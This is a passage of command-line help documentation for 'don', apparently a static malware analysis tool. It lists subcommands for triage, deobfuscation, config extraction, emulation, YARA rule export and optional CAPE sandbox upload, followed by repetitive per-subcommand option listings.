  deobf           Script: peel obfuscation layer by layer and print the readable text of each layer (static, nothing runs)
  py              Python: PyInstaller archive listing + .pyc/marshal bytecode to pseudo-source. Static only. --raw for the opcode listing
  elf             ELF: dependencies, RPATH checks, symbols, section entropy
  decompile       Java bytecode to pseudo-source (class or jar). Static only. --raw for the instruction listing
  config-extract  CAPE-style static config/indicator extraction (C2-like endpoints, mutexes, persistence, commands, base64 payloads). Pattern based, nothing executed
  dotnet          .NET metadata overview: streams, identifier names, hard-coded string literals (no IL decompile)
  carve           Find embedded PE/archive/document payloads (and single-byte-XOR PEs); optional --out DIR writes them as .bin files
  overlay         Data appended after the last section (overlay), if any
  entropy         Where high-entropy (packed/encrypted) regions actually live
  timeline        Build timeline: compile stamp, Rich tools, certs, manifest, overlay
  yara-export     Emit a starter YARA rule from this file's IOCs and hashes. Works on PE (richer rule) and any other file (strings/hashes rule)
  similar         Fuzzy-hash similarity (ssdeep-style) between the file and another file
  hashes          MD5, SHA-256 and imphash
  compiler        Which language / compiler built this file (with evidence)
  apis            Interesting API imports grouped by capability (injection, anti-debug, crypto...)
  packed          Packed/encrypted heuristics with reasons
  strings         Extract strings (ASCII + UTF-16LE)
  net             Static network analysis: network imports + URLs / IPs / domains in strings
  live            LIVE: network connections of running processes (does not run the file)
  disasm          Disassemble (default: entry point). --func accepts a name or hex address
  functions       List functions found by recursive descent (--with-apis: only those referencing an interesting API)
  graph           Basic blocks and control-flow graph (text, or Graphviz with --dot)
  pseudo          Simplified pseudo-C with structure recovery (if/while, stack vars, call args)
  packers         Packer/protector detection (UPX, Themida, VMProtect, Enigma, ASPack, ... + heuristics)
  unpack          Static unpacking for open/documented formats (UPX decoded natively in Rust; official `upx -d` as fallback). Commercial protectors (Themida, VMProtect, Denuvo, HWID licensing) are not unpacked
  crypto          Crypto algorithm identification: constant tables (AES, SHA-256, MD5, ChaCha...), base64, crypto API imports
  behavior        Behavior patterns: injection chains, persistence, anti-debug / anti-VM, keylogging (capability, not proof)
  profile         Heuristic behavior and family guess: what the file does, how it encrypts, where it writes, which family markers it carries. --emulate adds the fake-environment trace
  vt              VirusTotal: hash lookup (sends only the sha256). --relations adds contacted domains/IPs/dropped files. --upload sends the FILE (needs --yes). --set-key reads the API key from stdin; --forget-key deletes it
  ai-summary      AI summary of the static analysis: sends the report text to YOUR chosen LLM provider (OpenRouter / OpenAI-compatible / Anthropic / Gemini). Key stored locally only; the configured model is used exactly as written, never a paid fallback
  ransom          Ransomware variant report: extension, note, crypto scheme, recovery sabotage, targets, payment - each with evidence
  why             Explain every number behind the verdicts (rules, API score, packing, type guess) so a false positive can be judged
  known-good      Known-good list for false positives: --add/--remove this exact file (sha256), --ignore-rule/--unignore-rule NAME, --list. Findings stay visible
  diedb           Detect It Easy database: runs the bundled DIE PE scripts (packers, protectors, compilers, linkers, installers) in an embedded JS engine. Nothing from the file is executed. --stats prints script coverage
  anomalies       PE anomalies: structural oddities (WX sections, odd entry point, high-entropy overlay, ...)
  xrefs           Cross-references (code + data). --to <addr> filters to one target
  callgraph       Whole-file direct-call graph (text summary, or Graphviz with --dot)
  mitre           MITRE ATT&CK techniques suggested by the imports + capability score
  classify        String classification: registry keys, paths, mutexes, user-agents, emails, crypto addresses, base64/hex blobs
  loadconfig      Load Config directory: security cookie, SEH table, Control Flow Guard flags
  exceptions      Exception directory (.pdata RUNTIME_FUNCTION entries, x64)
  report          Full self-contained report: --html out.html and/or --md out.md
  switches        Jump-table / switch-table recovery (tables of code pointers found via rip-relative reads)
  deadcode        Executable bytes no discovered function covers (dead code / indirect-only code)
  vm-correlate    Correlate VM-run artifacts (ProcMon CSV / Regshot / dropped files) with the static analysis. Read-only
  vm-handoff      Package the file for YOUR OWN isolated offline VM (checklist + sha256 manifest). Don never touches a VM
  emulate         Emulate the file in don's own user-mode "mini VM": interpreted x86-64 (never runs natively) + fake Windows API layer (fake files/registry/network). Step-limited. Coverage is a documented subset; unsupported instructions stop the run
  decode          Try to decode an unknown payload automatically: compression (zlib, gzip, raw deflate, LZMA), base64/hex, single-byte and repeating-key XOR (including a repeating key under a single-byte one), RC4, AES-128/192/256 in ECB, CBC and CTR, ChaCha20 and TEA/XTEA/XXTEA - layer after layer - and report the method, the key and what came out. Bounded in time and depth. Nothing is executed
  rules           Match YARA-style rules (own engine, subset: text/nocase/wide/hex/regex-lite strings, any/all/N of, and/or/not, filesize, pe.imports, pe.number_of_sections). With no file, runs the default ruleset: bundled generic heuristics plus the embedded community bundle (signature-base, Elastic protections-artifacts)
  diff            Diff against another PE file (imports/exports/sections/IOCs/toolchain/verdict)
  xstrings        Single-byte-XOR encrypted string discovery (tries all 255 keys)
  batch           Batch: analyze every PE in a directory (pass the directory as <file>), one JSON summary per file + index
  help            Print this message or the help of the given subcommand(s)

Arguments:
  <FILE>  Path to the PE file (.exe / .dll / .sys)

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help
  -V, --version                Print version

```

### A.1 `info`

```text
Everything except disassembly/pseudo-C (default)

Usage: don <FILE> info [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.2 `archive`

```text
Scan a whole ZIP archive: every file inside extracted in memory and statically scanned (nothing executed)

Usage: don <FILE> archive [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.3 `asar`

```text
Electron asar archive: list files, or extract with --extract DIR (static, nothing executed)

Usage: don <FILE> asar [OPTIONS]

Options:
      --extract <EXTRACT>      Extract every file to this directory
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.4 `headers`

```text
File header, optional header, flags

Usage: don <FILE> headers [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.5 `sections`

```text
Sections with entropy and flags

Usage: don <FILE> sections [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.6 `imports`

```text
Imported functions grouped by DLL (includes delay-load imports)

Usage: don <FILE> imports [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.7 `exports`

```text
Exported functions

Usage: don <FILE> exports [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.8 `pdb`

```text
PDB path / GUID / age from the debug directory

Usage: don <FILE> pdb [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.9 `resources`

```text
Resources: tree, version info, manifest

Usage: don <FILE> resources [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.10 `tls`

```text
TLS callbacks (code that runs BEFORE the entry point)

Usage: don <FILE> tls [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.11 `relocs`

```text
Base relocation table summary

Usage: don <FILE> relocs [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.12 `cert`

```text
Authenticode certificates + signed-digest check (chain/RSA signature/timestamp NOT verified)

Usage: don <FILE> cert [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.13 `dynamic`

```text
Run the file on YOUR OWN CAPE server (upload, poll, fetch report). Needs --yes. Never runs it locally

Usage: don <FILE> dynamic [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --server <SERVER>        server URL (default: cape_url from the config file)
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --token <TOKEN>          API token (default: DON_CAPE_TOKEN env var or cape_token from the config file)
      --machine <MACHINE>      analysis VM name (optional)
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --max-wait <MAX_WAIT>    give up after this many seconds [default: 1800]
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --task <TASK>            collect an ALREADY-SUBMITTED task id instead of uploading again (no upload, no --yes needed)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --shots <SHOTS>          save the guest VM's screenshots (PNG) into this folder
      --json-file <JSON_FILE>  write the summarized dynamic result as JSON to this file
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.14 `ioc`

```text
IOC export: JSON (default) or --stix for a STIX 2.1 bundle. Works on PE, Java, script and unknown files

Usage: don <FILE> ioc [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --stix                   
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.15 `yara`

```text
Generate a YARA rule from the file's static strings (review before use)

Usage: don <FILE> yara [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.16 `triage`

```text
One-screen triage: type, verdict, top reasons, next commands. Works on any file type

Usage: don <FILE> triage [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.17 `case`

```text
Write a case folder (IOC json, STIX, YARA, summary, recovered source/layers). The sample is not copied

Usage: don <FILE> case [OPTIONS] --out <OUT>

Options:
      --json                   Print JSON instead of text
      --out <OUT>              
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.18 `il`

```text
.NET: CIL method bodies as instruction list (--raw) or approximate pseudo-C#. Static only

Usage: don <FILE> il [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --raw                    
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.19 `deobf`

```text
Script: peel obfuscation layer by layer and print the readable text of each layer (static, nothing runs)

Usage: don <FILE> deobf [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.20 `py`

```text
Python: PyInstaller archive listing + .pyc/marshal bytecode to pseudo-source. Static only. --raw for the opcode listing

Usage: don <FILE> py [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --raw                    
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.21 `elf`

```text
ELF: dependencies, RPATH checks, symbols, section entropy

Usage: don <FILE> elf [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.22 `decompile`

```text
Java bytecode to pseudo-source (class or jar). Static only. --raw for the instruction listing

Usage: don <FILE> decompile [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --raw                    
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.23 `config-extract`

```text
CAPE-style static config/indicator extraction (C2-like endpoints, mutexes, persistence, commands, base64 payloads). Pattern based, nothing executed

Usage: don <FILE> config-extract [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.24 `dotnet`

```text
.NET metadata overview: streams, identifier names, hard-coded string literals (no IL decompile)

Usage: don <FILE> dotnet [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.25 `carve`

```text
Find embedded PE/archive/document payloads (and single-byte-XOR PEs); optional --out DIR writes them as .bin files

Usage: don <FILE> carve [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --out <OUT>              
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.26 `overlay`

```text
Data appended after the last section (overlay), if any

Usage: don <FILE> overlay [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.27 `entropy`

```text
Where high-entropy (packed/encrypted) regions actually live

Usage: don <FILE> entropy [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.28 `timeline`

```text
Build timeline: compile stamp, Rich tools, certs, manifest, overlay

Usage: don <FILE> timeline [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
